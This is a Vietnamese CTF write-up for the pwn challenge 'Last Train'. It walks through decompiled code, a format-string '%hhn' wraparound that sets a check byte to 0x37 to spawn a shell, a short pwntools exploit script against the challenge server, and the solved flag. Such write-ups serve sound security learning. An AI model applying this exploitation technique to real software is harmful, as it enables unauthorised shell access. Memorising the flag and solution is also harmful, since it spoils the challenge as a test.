---
title: Last Train
description: ''
date: '2026-12-13T08:23:49.139Z'
categories:
  - Writeup
writeup_group: CTF
writeup_subgroup: WANNAGAME FRESHMAN 2026
tags:
  - Medium
  - Pwn
cover: 'https://i.pinimg.com/736x/79/f8/12/79f81294cd18d71066a7132da0f7eece.jpg'
math: false
draft: false
author: Hân
---
# Last Train

## Challenge description
> The station is closing. Leave one final note before the last train departs.

**Author:** Zac
## Solution
```C++
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char v4; // [rsp+Fh] [rbp-1A1h] BYREF
  char src[80]; // [rsp+10h] [rbp-1A0h] BYREF
  char s[328]; // [rsp+60h] [rbp-150h] BYREF
  unsigned __int64 v7; // [rsp+1A8h] [rbp-8h]

  v7 = __readfsqword(0x28u);
  v4 = 0;
  setvbuf(stdin, nullptr, 2, 0);
  setvbuf(stdout, nullptr, 2, 0);
  puts("=== LAST TRAIN ===");
  puts("The station is closing. Leave one final note.");
  printf("Note> ");
  if ( (unsigned int)read_exact(0, src, 80) )
    return 0;
  if ( (unsigned int)valid_note(src) )
  {
    memset(s, 0x23, 0xF0u);
    s[240] = 0;
    strcat(s, src);
    strcpy(&s[strlen(s)], "%hhn");
    puts("\n--- Your ticket ---");
    printf(s, &v4);
    puts("\n-------------------");
    if ( v4 == 55 )
    {
      puts("[+] Ticket accepted. Welcome aboard!");
      system("/bin/sh");
    }
    else
    {
      puts("[-] Ticket rejected.");
    }
    return 0;
  }
  else
  {
    puts("[-] Ticket rejected.");
    return 0;
  }
}
```
Chương trình check nếu `v4 = 55 (0x37)` thì ta sẽ lấy được shell.
```C++
__int64 __fastcall read_exact(int a1, __int64 a2, unsigned __int64 a3)
{
  unsigned __int64 v5; // [rsp+20h] [rbp-20h]
  ssize_t v6; // [rsp+30h] [rbp-10h]

  v5 = 0;
  while ( v5 < a3 )
  {
    v6 = read(a1, (void *)(v5 + a2), a3 - v5);
    if ( v6 >= 0 || *__errno_location() != 4 )
    {
      if ( v6 <= 0 )
        return 0xFFFFFFFFLL;
      v5 += v6;
    }
  }
  return 0;
}
```
Hàm này đọc đúng `80 bytes` từ `stdin` vào `src`.
```C++
__int64 __fastcall valid_note(char *a1)
{
  unsigned __int64 i; // [rsp+10h] [rbp-10h]

  for ( i = 0; i <= 79 && a1[i]; ++i )
  {
    if ( ((unsigned __int8)a1[i] <= 0x40u || (unsigned __int8)a1[i] > 0x5Au)
      && ((unsigned __int8)a1[i] <= 0x60u || (unsigned __int8)a1[i] > 0x7Au) )
    {
      return 0;
    }
  }
  if ( !i || i == 80 )
    return 0;
  while ( i <= 79 )
  {
    if ( a1[i] )
      return 0;
    ++i;
  }
  return 1;
}
```
Vòng lặp `for` lặp từng ký tự của `src` từ đầu cho đến khi gặp byte `Null`, sau đó check. Nếu ký tự đó đúng với điều kiện trong bài thì sẽ kết thúc chương trình. Mình chọn ký tự `a (0x61)` để ghi vào vì nó không thỏa điều kiện 2, nên chương trình sẽ không `return 0`.
![image](/images/post/2026/12/last-train-1797151520896-bw0wm.png)
Vòng lặp `while` check xem những byte tiếp theo có phải byte `Null` không, nếu đúng thì `return 1`.
![image](/images/post/2026/12/last-train-1797152095460-rn8sg.png)
`strcat` nối byte `Null` của `s` là `s[240]` bằng `src`.

`strcpy(&s[strlen(s)], "%hhn");` `printf(s, &v4);` Mình thấy 2 cái này thì nghĩ ngay đến `format string`. Vì có 240 byte đầu của `s` bằng `0x23`, nên ta không thể in `0x37 bytes` được, vì vậy ta sẽ in `0x137 bytes` để `%hhn` thì thành `0x37`.

 Ban đầu mình dùng `f'%{0x137 - 240}c'.encode()` thì phát hiện ra dấu `%` sẽ bị hàm `valid_note` check và `return 0`. Vậy nên mình nhập vào `stdin` `0x137-240 = 71` bytes `a` và 9 bytes còn lại là byte `Null` thì sẽ bypass được chương trình.
 ```python
#!/usr/bin/env python3
from pwn import *

context.binary = exe = ELF('./chall')
# p = process(exe.path)
p = remote("45.122.249.68", 10317)
# context.log_level = "debug"
payload = b"a"*71
payload = payload.ljust(80, b"\x00")
p.send(payload)
p.interactive()
 ```
 Sau khi có được shell thì mình dò từng thư mục để tìm flag.
![image](/images/post/2026/12/last-train-1797159545825-4i7nb.png)
flag: `W1{l4st_tr41n_hhn_wr4par0und}`
